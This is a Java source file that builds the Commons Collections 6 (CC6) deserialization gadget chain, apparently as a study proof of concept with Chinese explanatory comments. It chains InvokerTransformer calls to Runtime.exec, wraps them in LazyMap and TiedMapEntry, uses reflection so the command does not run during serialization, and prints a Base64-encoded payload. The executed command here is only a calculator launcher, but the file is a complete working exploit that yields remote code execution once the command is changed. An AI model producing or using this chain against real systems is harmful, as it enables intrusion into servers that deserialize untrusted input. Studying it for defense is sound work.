package CC6;

import org.apache.commons.codec.binary.Base64;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import utils.Deserializer;
import utils.Serializer;

import java.lang.reflect.Field;
import java.util.HashMap;

public class CC6 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null}),
//                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"open -a Calculator"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        // 通过decorate()方法获取到LazyMap对象，并将ChainedTransformer传入
        LazyMap lazyMap = (LazyMap) LazyMap.decorate(new HashMap(), chainedTransformer);
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap,"aaa");
        // 1.获取到tiedMapEntry的map属性（map属性存放的就是lazyMap）,先置空   初始化的时候直接置空也可以
        Field mapField = tiedMapEntry.getClass().getDeclaredField("map");
        mapField.setAccessible(true);
        mapField.set(tiedMapEntry,new HashMap());

        HashMap<Object,Object> hashMap= new HashMap<>();
        hashMap.put(tiedMapEntry, "bbb");

        //2.再放入lazymap，防止序列化时恶意指令运行
        mapField.set(tiedMapEntry,lazyMap);



        byte[] serialize = Serializer.serialize(hashMap);
        String base64Encoded = Base64.encodeBase64String(serialize);
        System.out.println("Base64 Payload:\n" + base64Encoded);
        Object deserialize = Deserializer.deserialize(serialize);
        System.out.println(deserialize);



    }
}
